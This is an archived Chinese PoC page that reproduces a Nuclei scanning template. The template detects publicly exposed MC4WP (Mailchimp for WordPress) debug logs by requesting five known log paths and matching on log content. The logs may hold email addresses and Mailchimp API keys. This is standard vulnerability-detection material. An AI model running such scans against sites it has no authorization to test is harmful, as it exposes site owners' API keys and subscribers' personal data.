---
title: 'wp-mailchimp-log-exposure: WordPress MC4WP - Debug Log Exposure'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Mailchimp
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-mailchimp-log-exposure.yaml
biupoc_url: https://poc.biu.life/ti/o5wl4ej997XL8MkCpcBXEFwNEDfFc1LxGdw1dq8hM_V01rd0mgQSy4eFdoNzcPOkal4o17f4Y-704BPpIQldhGU6EqfGKk74loBaPth4VLedOg
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/1611
- https://www.mc4wp.com/kb/how-to-enable-log-debugging/
- https://github.com/ibericode/mailchimp-for-wordpress/issues/281
- https://blog.detectify.com/industry-insights/gehaxelt-how-wordpress-plugins-leak-sensitive-information-without-you-noticing/
- https://atomicedge.io/cve-proof/cve-2026-1781-mailchimp-for-wp-version-4-11-1-medium-vulnerability-proof-of-concept/
- https://wpscan.com/vulnerability/0c876e7e-cfe9-4ae8-bd01-5058fa94969c
- https://wordpress.org/plugins/mailchimp-for-wp/
- https://www.mc4wp.com/kb/troubleshooting/
---

# wp-mailchimp-log-exposure: WordPress MC4WP - Debug Log Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/o5wl4ej997XL8MkCpcBXEFwNEDfFc1LxGdw1dq8hM_V01rd0mgQSy4eFdoNzcPOkal4o17f4Y-704BPpIQldhGU6EqfGKk74loBaPth4VLedOg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Mailchimp
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Detected WordPress Mailchimp for WordPress (MC4WP) debug log. The log file may contain email addresses, Mailchimp API keys, and error details.

## PoC

```yaml
id: wp-mailchimp-log-exposure

info:
  name: WordPress MC4WP - Debug Log Exposure
  author: aashiq,0x_Akoko
  severity: medium
  description: |
    Detected WordPress Mailchimp for WordPress (MC4WP) debug log. The log file may contain email addresses, Mailchimp API keys, and error details.
  reference:
    - https://wordpress.org/plugins/mailchimp-for-wp/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N
    cvss-score: 5.3
    cwe-id: CWE-200
  metadata:
    verified: true
    max-request: 5
  tags: wordpress,wp-plugin,mailchimp,mc4wp,exposure,logs,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/uploads/mc4wp-debug.log"
      - "{{BaseURL}}/wp-content/uploads/mc4wp-debug-log.php"
      - "{{BaseURL}}/wp-content/uploads/mailchimp-for-wp/debug-log.php"
      - "{{BaseURL}}/wp-content/uploads/sites/1/mc4wp-debug-log.php"
      - "{{BaseURL}}/wp-content/uploads/sites/1/mailchimp-for-wp/debug-log.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "<?php exit; ?>")'
          - 'contains_any(body, "MailChimp API", "MailChimp lists", "mailchimp.com")'
          - 'regex("\\[(\\d{4}-\\d{2}-\\d{2} \\d{2}:\\d{2}:\\d{2})\\] (ERROR|WARNING):", body)'
        condition: and
# digest: 490a0046304402202683dc70eca92afc4a622cf08649eed72382c07b1515463f57031a4b78ad8bfe0220392b81f8c260a89b0c2025b4d231b697eac8eca263a29f83be98b3bee67608fc:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-mailchimp-log-exposure-wordpress-mc4wp-debug-log-exposure.yaml`](../../pocs/2025/2025_wp-mailchimp-log-exposure-wordpress-mc4wp-debug-log-exposure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-mailchimp-log-exposure.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/1611
- https://www.mc4wp.com/kb/how-to-enable-log-debugging/
- https://github.com/ibericode/mailchimp-for-wordpress/issues/281
- https://blog.detectify.com/industry-insights/gehaxelt-how-wordpress-plugins-leak-sensitive-information-without-you-noticing/
- https://atomicedge.io/cve-proof/cve-2026-1781-mailchimp-for-wp-version-4-11-1-medium-vulnerability-proof-of-concept/
- https://wpscan.com/vulnerability/0c876e7e-cfe9-4ae8-bd01-5058fa94969c
- https://wordpress.org/plugins/mailchimp-for-wp/
- https://www.mc4wp.com/kb/troubleshooting/
